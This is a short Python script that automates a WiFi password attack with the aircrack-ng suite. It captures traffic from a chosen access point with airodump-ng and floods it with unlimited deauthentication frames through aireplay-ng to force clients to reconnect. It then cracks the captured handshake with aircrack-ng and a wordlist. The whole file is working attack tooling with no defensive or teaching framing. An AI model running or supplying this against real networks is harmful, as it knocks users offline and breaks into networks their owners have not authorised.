import subprocess
import time
def opration(k):
   s=input("[+]Enter bssid:").strip()
   c=input("[+]Enter chennel:").strip()
   f=input("[+]File name:").strip()
   a=f"sudo airodump-ng  -w {f} -c {c} --bssid  {s} {k}" 
   d=f"sudo aireplay-ng --deauth 0 -a {s}  {k}"
   subprocess.Popen(["x-terminal-emulator", "-e", "bash", "-c", f"{a}; exec bash"])#use for open new tab
   time.sleep(60)
   subprocess.Popen(["x-terminal-emulator", "-e", "bash", "-c", f"{d}; exec bash"])
   while  True:  
    r=input("[+]Can you want to stop and crack password(n or y):").strip().lower() 
    if r=="y":
        subprocess.run(["sudo", "pkill", "-SIGINT", "-f", "airodump-ng"])#use as kill proecss and close terminal
        subprocess.run(["sudo", "pkill", "-SIGINT", "-f", "aireplay-ng"]) 
        x=input("[+]Word list path:").strip()
        subprocess.run(["sudo", "aircrack-ng", f"{f}-01.cap", "-w", x])
        break
    elif r=="n":
        print("[*] Continuing capture. Press 'y' when you are ready to crack.")
                                                                                       